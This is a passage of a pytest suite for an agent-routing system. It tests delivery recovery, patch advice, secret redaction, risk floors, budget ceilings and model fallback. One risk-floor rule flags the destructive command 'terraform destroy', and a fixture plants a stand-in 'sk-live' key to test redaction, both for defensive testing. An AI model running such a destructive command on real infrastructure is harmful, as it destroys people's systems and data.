#: Ways to make a file the router cannot read: one root cannot read either, and one only
#: a user cannot (root reads any file whatever its bits).
_UNREADABLE = [
    "link",
    pytest.param(
        "permissions",
        marks=pytest.mark.skipif(os.geteuid() == 0, reason="root reads any file"),
    ),
]


@pytest.mark.parametrize("unreadable", ["directory", *_UNREADABLE[1:]])
def test_a_restart_that_cannot_read_one_path_does_not_take_the_write_for_done(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, unreadable: str
) -> None:
    from agent_router.ledger import delivery

    def stopped(*_: Any) -> None:
        raise _Stopped

    monkeypatch.setattr(delivery, "_place", stopped)
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.undo()
    path = here.repository / "docs" / "a.md"
    if unreadable == "directory":
        # A directory where the file is: what it holds cannot be read as the file, by root
        # either.
        path.unlink()
        path.mkdir()
    else:
        path.chmod(0)
    try:
        _restart(here)
    finally:
        if unreadable == "permissions":
            path.chmod(0o644)
    result = here.served.result(submitted.run_id)
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "uncertain"
    assert result.delivery is not None and result.delivery.paths == ("docs/a.md",)
    assert "uncertain_external_action" in [blocker.code for blocker in result.blockers]
    assert result.patch is not None and result.patch.file is not None
    assert (here.repository / "docs" / "b.md").read_text() == "Beta has a typo: teh.\n"


def test_a_path_the_person_already_changed_as_the_patch_does_is_no_evidence_of_a_write(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import delivery

    def stopped(*_: Any) -> None:
        raise _Stopped

    monkeypatch.setattr(delivery, "_place", stopped)
    here = _two_files(tmp_path)
    submitted = here.served.submit(here.request("Fix the typos in docs/a.md and docs/b.md."))
    # The person makes one of the fixes themselves: that path needs no write.
    (here.repository / "docs" / "a.md").write_text("a fixed\n")
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.undo()
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "absent"
    assert result.delivery is not None and result.delivery.state == "failed"
    assert result.delivery.paths == () and result.delivery.left == ()
    assert "nothing of it is there" in result.delivery.explanation


def test_a_new_file_a_checkout_converts_is_not_left_out_of_the_advice(tmp_path: Path) -> None:
    adding = {**_writer("write", "WRITE: add docs/new.txt."), "write_scope": ["docs/new.txt"]}
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(adding),
        writes_if=[{"seen": "WRITE:", "writes": {"docs/new.txt": "hello\n"}}],
    )
    (here.repository / ".gitattributes").write_text("*.txt working-tree-encoding=UTF-16LE\n")
    _git(here.repository, "add", ".gitattributes")
    _git(here.repository, "commit", "-q", "-m", "attributes")
    submitted = here.served.submit(here.request("Add docs/new.txt."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.delivery is not None, (result.status, result.blockers, result.error)
    assert result.delivery.state == "conflicted"
    assert result.delivery.conflicts == ("docs/new.txt",)
    assert result.patch is not None and result.patch.file is not None
    [blocker] = result.blockers
    assert "--exclude" not in blocker.message
    assert blocker.message.endswith(f"then: git apply --3way {result.patch.file}")


@pytest.mark.parametrize("unreadable", _UNREADABLE)
def test_checkout_attributes_git_cannot_read_leave_the_tree_unwritten(
    tmp_path: Path, unreadable: str
) -> None:
    adding = {**_writer("write", "WRITE: add docs/new.txt."), "write_scope": ["docs/new.txt"]}
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(adding),
        writes_if=[{"seen": "WRITE:", "writes": {"docs/new.txt": "hello\n"}}],
    )
    submitted = here.served.submit(here.request("Add docs/new.txt."))
    # The person's own attributes, not committed, that git cannot read.
    attributes = here.repository / ".gitattributes"
    if unreadable == "link":
        # Git does not follow a link in the working tree's place of an attributes file.
        (here.repository / "rules").write_text("*.txt working-tree-encoding=UTF-16LE\n")
        attributes.symlink_to("rules")
    else:
        attributes.write_text("*.txt working-tree-encoding=UTF-16LE\n")
        attributes.chmod(0)
    try:
        here.run(submitted.run_id)
    finally:
        if unreadable == "permissions":
            attributes.chmod(0o644)
    result = here.served.result(submitted.run_id)
    assert result.delivery is not None and result.delivery.state == "failed"
    assert "could not read everything" in result.delivery.explanation
    assert here.ledger.run(submitted.run_id).actions[("write-working-tree", None)] == "absent"
    assert result.patch is not None and result.patch.file is not None
    assert not (here.repository / "docs" / "new.txt").exists()


def test_the_advice_leaves_out_exactly_the_files_removed_whatever_their_names(
    tmp_path: Path,
) -> None:
    from agent_router.ledger.executor import _not_delivered

    repository = tmp_path / "repo"
    repository.mkdir()
    _git(repository, "init", "-q")
    for name in ("doc*.md", "doc1.md", "doc[1].md", "doc a.md"):
        (repository / name).write_text("one\n")
    _git(repository, "add", "-A")
    _git(repository, "commit", "-q", "-m", "first")
    for name in ("doc*.md", "doc1.md", "doc[1].md", "doc a.md"):
        (repository / name).write_text("two\n")
    patch = tmp_path / "the run's.patch"
    patch.write_bytes(
        subprocess.run(
            ["git", "-C", str(repository), "diff", "--full-index"], capture_output=True, check=True
        ).stdout
    )
    _git(repository, "checkout", "-q", "--", ".")
    removed = ("doc*.md", "doc[1].md")
    for name in removed:
        _git(repository, "--literal-pathspecs", "rm", "-q", "--", name)
    told = Delivery(
        subject=RevisionSubject(
            base_revision="1" * 40, head_revision="2" * 40, diff_digest="sha256:" + "3" * 64
        ),
        directory=str(repository),
        state="conflicted",
        conflicts=removed,
        explanation="nothing was written",
    )
    message = _not_delivered(told, str(patch), removed)
    command = message.split("then: ", 1)[1].split(" (a file", 1)[0]
    subprocess.run(["sh", "-c", command], cwd=repository, check=True, capture_output=True)
    assert (repository / "doc1.md").read_text() == "two\n"
    assert (repository / "doc a.md").read_text() == "two\n"
    assert not (repository / "doc*.md").exists() and not (repository / "doc[1].md").exists()


def test_advice_that_does_not_fit_names_the_fields_and_cuts_no_command() -> None:
    from agent_router.ledger.executor import _not_delivered

    told = Delivery(
        subject=RevisionSubject(
            base_revision="1" * 40, head_revision="2" * 40, diff_digest="sha256:" + "3" * 64
        ),
        directory="/srv/work",
        state="conflicted",
        conflicts=("docs/gone.md",),
        explanation="nothing was written: " + "x" * 300,
    )
    file = "/var/lib/agent-router/" + "deep/" * 110 + "run.patch"
    message = _not_delivered(told, file, ("docs/gone.md",))
    assert len(message) <= 500 and file not in message and "/var/lib" not in message
    assert "patch.file" in message and "delivery.directory" in message
    assert message.endswith("escaped with \\")


def test_a_patch_the_gate_does_not_accept_is_never_written_into_the_working_tree(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    begin = SqliteLedger.begin_action
    begun: list[str] = []

    def asked(self: Any, run_id: str, key: Any, revision: Any = None) -> Any:
        begun.append(key)
        return begin(self, run_id, key, revision)

    monkeypatch.setattr(SqliteLedger, "begin_action", asked)
    here = machine(tmp_path, required_checks=["terraform-plan"])
    before = _seen(here.repository)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.gate is not None and result.gate.decision != "accepted"
    assert "missing_evidence" in [blocker.code for blocker in result.blockers]
    assert result.delivery is None and result.patch.file is not None
    assert _seen(here.repository) == before
    _no_branch(here)
    # Not even begun: the executor asks for the write only with the gate's acceptance.
    assert begun == []


def test_a_reviewer_is_shown_the_change_made_safe_and_whole_or_not_at_all(
    here: Machine,
) -> None:
    from agent_router.contracts.plan import PlanNode
    from agent_router.intake import context as contexts
    from agent_router.ledger import executor as executing
    from agent_router.ledger.workspaces import Change, Workspaces

    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    identity = here.ledger.identity(submitted.run_id)
    pinned = here.configuration.restore(
        identity, GitDirectory.from_json(here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE))
    )
    refreshed = here.configuration.refresh(pinned)
    assert refreshed is not None
    context = contexts.words_only(
        refreshed,
        identity,
        here.ledger.request(submitted.run_id),
        use_mode=executing.use_mode_of(identity),
        clock=lambda: datetime.now(UTC),
    )
    directory = here.state / "runs" / submitted.run_id
    directory.mkdir(parents=True, exist_ok=True)
    spaces = Workspaces(
        here.repository, directory, submitted.run_id, identity.workspace.base_revision
    )
    spaces.open()

    def changed(text: str, name: str) -> str:
        lease = spaces.worktree(name, spaces.base)
        (lease.path / "docs" / "a.md").write_text(text)
        change = spaces.collect(lease, ["docs/**"])
        assert isinstance(change, Change)
        return change.commit

    runner = object.__new__(executing._Runner)
    runner._executor = here.executor
    runner._run = executing._Run(
        identity,
        here.ledger.request(submitted.run_id),
        pinned,
        executing.use_mode_of(identity),
        directory,
        threading.Event(),
        context,
    )
    runner._spaces = spaces
    runner._found = {}
    review = PlanNode.parse(
        {
            "id": "review",
            "role": "reviewer",
            "title": "Review the change",
            "instructions": "Read the change.",
            "write_scope": [],
        }
    )
    # A reviewer of the plan's own, not a review the gate demands: it reads and reports.
    runner._schedule = SimpleNamespace(  # type: ignore[assignment]
        nodes={
            "review": SimpleNamespace(
                plan=review, round=1, asked=[], fixing=False, bound=None, ends=[], opened=0
            )
        },
        reviews={},
    )
    shown = runner._prompt(refreshed, review, changed("api_key = sk-live-abcdefghijklmnop\n", "a1"))
    assert isinstance(shown, executing._Prompt) and shown.review is None
    assert "abcdefghijklmnop" not in shown.text and "[redacted]" in shown.text
    whole = "".join(f"Line {number} of an ordinary document.\n" for number in range(40_000))
    refused = runner._prompt(refreshed, review, changed(whole, "a2"))
    assert isinstance(refused, NormalizedError) and "not reviewed in part" in refused.message


def test_a_floor_the_first_writer_s_work_meets_holds_the_next_one(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            {
                **_writer("second", "SECOND: polish docs/b.md.", after=("first",)),
                "write_scope": ["docs/b.md"],
            },
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha uses terraform destroy.\n"}},
            {"seen": "SECOND:", "writes": {"docs/b.md": "Beta.\n"}},
        ],
        codex=REVIEWS,
        risk_floors=[
            {
                "id": "destroys",
                "min_risk": "critical",
                "reason": "Says it destroys",
                "keywords": ["terraform destroy"],
            }
        ],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md and docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # The second writer is decided at the risk the first one's work reached: nobody may
    # implement at critical risk, so it is not dispatched.
    assert "second" not in _nodes(result), _nodes(result)
    assert result.status == "blocked" and result.patch is not None
    assert result.risk is not None and result.risk.effective.risk == "critical"


# --- review round 2 ----------------------------------------------------------------------------


def _ended(here: Machine, run_id: str) -> None:
    """The run ended, every dispatch with an end, its account too."""
    assert here.served.status(run_id).state in ("completed", "blocked", "failed", "cancelled")
    result = here.served.result(run_id)
    assert all(one.state not in ("queued", "running") for one in result.agent_runs)
    account = here.budgets.account(run_id)
    assert account.ended is not None and not account.running


def test_a_question_whose_launch_is_not_written_is_never_asked_and_the_run_ends(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path)
    launch = here.budgets.launch
    refused: list[str] = []

    def failing(run_id: str, agent_run_id: str, now: datetime) -> Any:
        if agent_run_id == attempt_id(run_id, "classify", 1):
            refused.append(agent_run_id)
            raise OSError("disk I/O error")
        return launch(run_id, agent_run_id, now)

    here.budgets.launch = failing  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert refused
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    [asked] = [one for one in result.agent_runs if one.node == "classify"]
    # Never launched: given back, and the client never asked.
    assert asked.state == "cancelled"
    hold = here.budgets.account(submitted.run_id).hold(asked.agent_run_id)
    assert hold is not None and not hold.launched and hold.counted_usd == 0
    assert not [
        seen
        for seen in clients.seen(here.program)
        if "claude-haiku-5-5" in seen["arguments"] and "--print" in seen["arguments"]
    ]


def test_a_question_left_open_before_is_closed_and_not_asked(tmp_path: Path) -> None:
    here = machine(tmp_path)
    reserve = here.budgets.reserve

    def replayed(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        # As if an earlier attempt of the same name had been held and never ended.
        return held if agent_run.node != "classify" else type(held)(held.hold, "replay")

    here.budgets.reserve = replayed  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    _ended(here, submitted.run_id)
    assert not [
        seen
        for seen in clients.seen(here.program)
        if "claude-haiku-5-5" in seen["arguments"] and "--print" in seen["arguments"]
    ]


def test_a_run_whose_end_cannot_be_written_is_recovered_not_left_running(
    tmp_path: Path,
) -> None:
    from agent_router.contracts.lifecycle import LedgerError

    here = machine(tmp_path)

    def refusing(*_: Any, **__: Any) -> Any:
        raise LedgerError(ErrorCode.INTERNAL, "the disk is full")

    here.ledger.finish = refusing  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.code == "interrupted"
    assert all(one.state not in ("queued", "running") for one in result.agent_runs)
    # The tree was written before the end failed: the ledger's own result says so.
    assert [(one.key, one.state) for one in result.external_actions] == [
        ("write-working-tree", "confirmed")
    ]


def test_a_plan_is_not_offered_under_terms_changed_while_it_was_made(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        plan=_plan(
            _writer("first", "FIRST: fix docs/a.md."),
            {**_writer("second", "SECOND: fix docs/b.md."), "write_scope": ["docs/b.md"]},
        ),
    )
    settle = here.budgets.settle
    trusted = here.directory / TRUSTED_POLICY_FILE

    def settled(run_id: str, agent_run: Any, now: datetime, **options: Any) -> Any:
        account = settle(run_id, agent_run, now, **options)
        if agent_run.node == "plan":
            # A valid new trusted policy that asks for review from low risk on.
            document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
            document["version"] = "99"
            document["review_from"] = "low"
            _yaml(trusted, document)
        return account

    here.budgets.settle = settled  # type: ignore[method-assign]
    submitted = here.served.submit(
        here.request("Fix docs/a.md, then look at docs/b.md.", mode="plan")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert "plan" in _nodes(result)
    assert result.status == "blocked", result.blockers
    assert "stale_evidence" in [blocker.code for blocker in result.blockers]


def _metered(models: dict[str, Any]) -> None:
    for model in models["models"]:
        if model["id"] == "claude-sonnet":
            model["auth"] = {"mode": "api_key", "credential": "env:AGENT_ROUTER_TEST_KEY"}
            model["cost"] = {
                "kind": "metered",
                "input_usd_per_mtok": "3.00",
                "output_usd_per_mtok": "15.00",
            }


def test_a_paid_model_whose_client_cannot_be_held_to_it_is_never_launched(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, registry=_metered)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", budget="3.00"))
    here.run(submitted.run_id)
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked", (result.error, result.blockers)
    # Known before it is chosen (ADR 0021): no step is routed to it, nothing is held for it.
    assert [b.code for b in result.blockers] == ["no_eligible_model"], result.blockers
    assert "cannot be launched or held here: claude-sonnet" in result.blockers[0].message
    assert not [one for one in result.agent_runs if one.node == "implement"]
    assert not [
        seen
        for seen in clients.seen(here.program)
        if "claude-sonnet-5-5" in seen["arguments"] and "--print" in seen["arguments"]
    ]


# --- the caller's manufacturer (ADR 0021) ------------------------------------------------------

#: Codex out of quota, whatever it is asked.
SPENT = {
    "out": [
        clients.CODEX_STARTED,
        clients.CODEX_TURN,
        {"type": "turn.failed", "error": {"message": "You've hit your usage limit. Try later."}},
    ],
    "exit": 1,
}


def _codex_asked_too(*roles: str) -> Callable[[dict[str, Any]], None]:
    """Codex qualified for the router's own questions as well, Haiku its classifier fallback."""

    def changed(models: dict[str, Any]) -> None:
        for model in models["models"]:
            if model["id"] == "gpt-codex":
                first = model["qualifications"][0]
                model["qualifications"] += [
                    {**first, "role": role, "max_risk": "critical"} for role in roles
                ]
                model["fallback"] = ["claude-haiku", "claude-sonnet"]

    return changed


def _reserved(
    here: Machine, result: Any
) -> list[tuple[str, str, str, str | None, tuple[str, ...]]]:
    """Every dispatch of the run as the usage log holds it: its node, model, decision, what
    it took over from, and why it was chosen."""
    nodes = {one.agent_run_id: one.node for one in result.agent_runs}
    return [
        (
            nodes[line.event.dispatch.agent_run_id],
            line.event.dispatch.model,
            line.event.decision,
            line.event.replaces,
            line.event.reasons,
        )
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "dispatch_reserved"
    ]


def _runs(program: Path) -> int:
    """How many tasks a client was started for."""
    return sum(1 for seen in clients.seen(program) if seen["arguments"][:2] == ["exec", "--json"])


README_PLAN = _plan(
    {
        "id": "fix-readme",
        "role": "implementer",
        "title": "Fix the typo in docs/README.md",
        "instructions": "Replace 'teh' with 'the' in docs/README.md.",
        "write_scope": ["docs/README.md"],
        "capabilities": ["edit-files"],
    }
)


def test_a_model_the_run_saw_run_out_is_not_chosen_again_by_any_of_its_steps(
    tmp_path: Path,
) -> None:
    here = machine(
        tmp_path,
        writes={"docs/README.md": "The monitoring role checks the disks.\n"},
        plan=README_PLAN,
        codex=SPENT,
        registry=_codex_asked_too("classifier", "planner"),
    )
    submitted = here.served.submit(here.request("Fix the typo in the docs.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    # Out of quota on the classifier's question: its registered fallback answers, and the
    # planner, the writer and the final diff's classifier pass Codex over. Codex ran once.
    assert _runs(tmp_path / "codex-bin" / "codex") == 1
    unavailable = ("only_qualified", "data_eligibility", "caller_manufacturer_unavailable")
    assert _reserved(here, result) == [
        (
            "classify",
            "gpt-codex",
            "initial",
            None,
            ("only_qualified", "data_eligibility", "caller_manufacturer"),
        ),
        (
            "classify",
            "claude-haiku",
            "fallback",
            "gpt-codex",
            (
                "only_qualified",
                "data_eligibility",
                "fallback_quota_exhausted",
                "caller_manufacturer_unavailable",
            ),
        ),
        ("plan", "claude-sonnet", "initial", None, unavailable),
        ("fix-readme", "claude-sonnet", "initial", None, unavailable),
        ("reassess", "claude-haiku", "initial", None, unavailable),
    ]
    [failed] = [one for one in result.agent_runs if one.model.registry_id == "gpt-codex"]
    assert failed.error is not None and failed.error.code == "quota_exhausted"


def test_a_model_the_work_saw_run_out_does_not_assess_the_work(tmp_path: Path) -> None:
    claimed = [
        clients.CODEX_STARTED,
        clients.CODEX_TURN,
        clients.codex_item("agent_message", text=json.dumps({**CLAIM, "model": "gpt-codex"})),
        clients.codex_done(),
    ]
    here = machine(
        tmp_path,
        # Codex answers its questions, and is out of quota for the work.
        codex={"out": claimed, "out_if": [{"seen": "You may change only files", **SPENT}]},
        registry=_codex_asked_too("classifier"),
    )
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert [(one.node, one.model.registry_id, one.state) for one in result.agent_runs] == [
        ("classify", "gpt-codex", "succeeded"),
        ("implement", "gpt-codex", "failed"),
        ("implement", "claude-sonnet", "succeeded"),
        # What the work saw run out is not asked about the work.
        ("reassess", "claude-haiku", "succeeded"),
    ]


def _codex_paid(models: dict[str, Any]) -> None:
    """Codex through an API key, paid by use: its client cannot be held to a dispatch's limits."""
    _codex_asked_too("classifier")(models)
    for model in models["models"]:
        if model["id"] == "gpt-codex":
            model["auth"] = {"mode": "api_key", "credential": "env:AGENT_ROUTER_TEST_KEY"}
            model["cost"] = {
                "kind": "metered",
                "input_usd_per_mtok": "1.25",
                "output_usd_per_mtok": "10.00",
            }


def test_a_caller_s_model_that_cannot_be_launched_here_is_passed_over_by_every_step(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, codex={}, registry=_codex_paid)
    submitted = here.served.submit(
        here.request("Fix the typo in docs/README.md.", budget="3.00", client="codex")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Codex is the caller's, and paid by use through a client that cannot be held to what
    # the budget holds: no step chooses it, and the run is done on what may be launched.
    assert result.status == "completed", (result.blockers, result.error)
    assert _runs(tmp_path / "codex-bin" / "codex") == 0
    assert [(node, model) for node, model, *_ in _reserved(here, result)] == [
        ("classify", "claude-haiku"),
        ("implement", "claude-sonnet"),
        ("reassess", "claude-haiku"),
    ]


class _HeldCodex(Codex):
    """Codex as if it could be held to a dispatch's token limits: a paid Codex may be held."""

    def capabilities(self) -> Any:
        return replace(super().capabilities(), token_limits=True)


def _sonnet_classifies_too(models: dict[str, Any]) -> None:
    """Codex paid by use and asked first; Sonnet a classifier too, Haiku its fallback."""
    _codex_paid(models)
    for model in models["models"]:
        if model["id"] == "claude-sonnet":
            first = model["qualifications"][0]
            model["qualifications"].append({**first, "role": "classifier", "max_risk": "critical"})
            model["fallback"] = ["claude-haiku"]


def test_a_question_the_budget_refused_takes_no_attempt_number(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Ranked as if nothing were known of what the work needs (``Executor._purse``): the
    # caller's Codex is asked first, and the budget refuses it.
    monkeypatch.setattr(Executor, "_purse", lambda self, run, work: lambda configuration: None)
    here = machine(
        tmp_path,
        plan=README_PLAN,
        codex={},
        adapters={"codex": _HeldCodex},
        registry=_sonnet_classifies_too,
    )
    # Sonnet asked to classify fails.
    rules_file = here.program.with_name("claude.json")
    rules = json.loads(rules_file.read_text(encoding="utf-8"))
    for rule in rules:
        if rule.get("when") == ["--print", "dontAsk", "claude-sonnet-5-5"]:
            rule["out_if"] = [{"seen": "ModelRiskClaim", "out": ["overloaded"], "exit": 1}]
    rules_file.write_text(json.dumps(rules), encoding="utf-8")
    submitted = here.served.submit(
        here.request("Fix the typo in the docs.", budget="0.0001", client="codex")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    # Codex is the caller's and asked first; the budget has no place for it. Sonnet, asked
    # next, fails, and Haiku takes over from it: attempts 1 and 2, as if Codex had never been
    # chosen.
    asked = [
        (one.node, one.model.registry_id, one.attempt)
        for one in result.agent_runs
        if one.node == "classify"
    ]
    assert asked == [("classify", "claude-sonnet", 1), ("classify", "claude-haiku", 2)]
    [first, then] = [one for one in result.agent_runs if one.node == "classify"]
    assert then.fallback_of == first.agent_run_id
    refused = [
        line.event
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "dispatch_refused"
    ]
    # Each refusal is recorded under an identity no dispatch has.
    assert refused and {event.reason for event in refused} == {"ceiling"}
    dispatched = {one.agent_run_id for one in result.agent_runs}
    assert not {event.agent_run_id for event in refused} & dispatched
    assert _runs(tmp_path / "codex-bin" / "codex") == 0


def test_a_model_whose_client_is_not_bound_here_is_passed_over_subscription_or_not(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, codex={}, registry=_codex_asked_too("classifier"))
    # The Codex login is still bound, its client no longer.
    bindings = here.directory / BINDINGS_FILE
    document = yaml.safe_load(bindings.read_text(encoding="utf-8"))
    document["runtimes"] = [
        one for one in document["runtimes"] if one["runtime_adapter"] != "codex"
    ]
    _yaml(bindings, document)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert [(node, model) for node, model, *_ in _reserved(here, result)] == [
        ("classify", "claude-haiku"),
        ("implement", "claude-sonnet"),
        ("reassess", "claude-haiku"),
    ]


def test_a_model_found_unseated_when_it_is_asked_is_not_sent_the_question(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.intake import classify

    # Ranked as if the Codex client were still bound; it is not when the question is sent.
    real = classify.classify

    def ranked_before(*arguments: Any, seen: Any = None, **options: Any) -> Any:
        def blind(terms: Any) -> Any:
            return replace(seen(terms), unlaunchable=frozenset())

        return real(*arguments, seen=blind if seen is not None else None, **options)

    monkeypatch.setattr(classify, "classify", ranked_before)
    here = machine(tmp_path, codex={}, registry=_codex_asked_too("classifier"))
    bindings = here.directory / BINDINGS_FILE
    document = yaml.safe_load(bindings.read_text(encoding="utf-8"))
    document["runtimes"] = [
        one for one in document["runtimes"] if one["runtime_adapter"] != "codex"
    ]
    _yaml(bindings, document)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Codex, chosen first, is seen unseated before anything is numbered or held: Haiku is
    # asked, as a first choice.
    assert result.status == "completed", (result.blockers, result.error)
    assert [(node, model) for node, model, *_ in _reserved(here, result)] == [
        ("classify", "claude-haiku"),
        ("implement", "claude-sonnet"),
        ("reassess", "claude-haiku"),
    ]
    [classified] = [one for one in result.agent_runs if one.node == "classify"]
    assert (classified.attempt, classified.fallback_of) == (1, None)


def test_planners_the_budget_has_no_money_for_block_the_run_on_the_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("AGENT_ROUTER_TEST_KEY", "stand-in-key-0123456789")

    def paid_planners(models: dict[str, Any]) -> None:
        _metered(models)
        _codex_paid(models)
        _codex_asked_too("planner")(models)

    here = machine(
        tmp_path,
        plan=README_PLAN,
        codex={},
        adapters={"codex": _HeldCodex, "claude-code": _HeldClaude},
        registry=paid_planners,
    )
    submitted = here.served.submit(
        here.request("Fix the typo in the docs.", budget="0.001", client="codex")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Haiku classifies for nothing; both planners are paid and refused on the ceiling, one after
    # the other. The budget, not the models, is why no plan was made.
    assert [one.node for one in result.agent_runs] == ["classify"]
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]
    assert "ceiling" in result.blockers[0].message


def _paid_haiku_free_codex(models: dict[str, Any]) -> None:
    """Sonnet the one writer, paid by use; Haiku paid too; Codex a free classifier."""
    _metered(models)
    _codex_asked_too("classifier")(models)
    for model in models["models"]:
        if model["id"] == "claude-haiku":
            model["auth"] = {"mode": "api_key", "credential": "env:AGENT_ROUTER_TEST_KEY"}
            model["cost"] = {
                "kind": "metered",
                "input_usd_per_mtok": "1.00",
                "output_usd_per_mtok": "5.00",
            }
        if model["id"] == "gpt-codex":
            model["qualifications"] = [
                each for each in model["qualifications"] if each["role"] != "implementer"
            ]


def test_the_caller_s_classifier_does_not_take_money_the_one_writer_needs(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("AGENT_ROUTER_TEST_KEY", "stand-in-key-0123456789")
    claimed = [
        clients.CODEX_STARTED,
        clients.CODEX_TURN,
        clients.codex_item("agent_message", text=json.dumps({**CLAIM, "model": "gpt-codex"})),
        clients.codex_done(),
    ]
    found: dict[str, list[tuple[str, str]]] = {}
    for budget in ("3.00", "1.08"):
        here = machine(
            tmp_path / budget,
            codex={"out": claimed},
            adapters={"claude-code": _HeldClaude},
            registry=_paid_haiku_free_codex,
        )
        submitted = here.served.submit(
            here.request("Fix the typo in docs/README.md.", budget=budget, client="claude-code")
        )
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        assert result.status == "completed", (budget, result.blockers, result.error)
        found[budget] = [(one.node, one.model.registry_id) for one in result.agent_runs]
    # With money to spare, the caller's Haiku classifies, and is charged for it. When Sonnet's
    # hold (1.08 USD) is all there is, a charge would leave the one writer none: the free
    # Codex classifies, and Sonnet does the work.
    assert found["3.00"][:2] == [("classify", "claude-haiku"), ("implement", "claude-sonnet")]
    assert found["1.08"][:2] == [("classify", "gpt-codex"), ("implement", "claude-sonnet")]


def test_a_run_with_no_dispatch_left_is_blocked_by_its_budget(tmp_path: Path) -> None:
    here = machine(tmp_path, plan=README_PLAN, codex={}, registry=_codex_asked_too("planner"))
    # The project allows one dispatch a run.
    policy = yaml.safe_load((here.repository / POLICY_FILE).read_text(encoding="utf-8"))
    policy["budget"]["max_agent_runs"] = 1
    _yaml(here.repository / POLICY_FILE, policy)
    _git(here.repository, "commit", "-q", "-am", "one dispatch")
    submitted = here.served.submit(here.request("Fix the typo in the docs.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # The classifier had the one dispatch; no planner can have another, whichever it is.
    assert [one.node for one in result.agent_runs] == ["classify"]
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]


def test_a_split_run_reaches_the_working_tree_only_once_each_of_its_reviews_approved(
    tmp_path: Path,
) -> None:
    """The delivery (ADR 0023) begins after the gate accepted the patch, and the gate accepts a
    split only with an approval of each part and of all of it (ADR 0022): a part its reviewer
    did not approve leaves the person's tree as it was, and nothing is begun."""
    split = _plan(
        _writer("first", "Write FIRST."),
        _writer("second", "Write SECOND.", after=("first",)),
    )
    approve = '{"verdict": "approve", "findings": []}'

    def run(name: str, part: str) -> tuple[Any, Machine, tuple[str, str, str]]:
        # A part's reviewer says ``part``; the reviewer of all the work approves.
        said = [
            {"seen": "Review one part of this run's work", "say": part},
            {"seen": "You review the work of other models", "say": approve},
        ]
        here = machine(
            tmp_path / name,
            writes={},
            writes_if=[
                {"seen": "Write FIRST.", "writes": {"docs/a.md": "First.\n"}},
                {"seen": "Write SECOND.", "writes": {"docs/a.md": "Second.\n"}},
            ],
            plan=split,
            codex={
                "out_if": [
                    {
                        "seen": one["seen"],
                        "out": [
                            clients.CODEX_STARTED,
                            clients.CODEX_TURN,
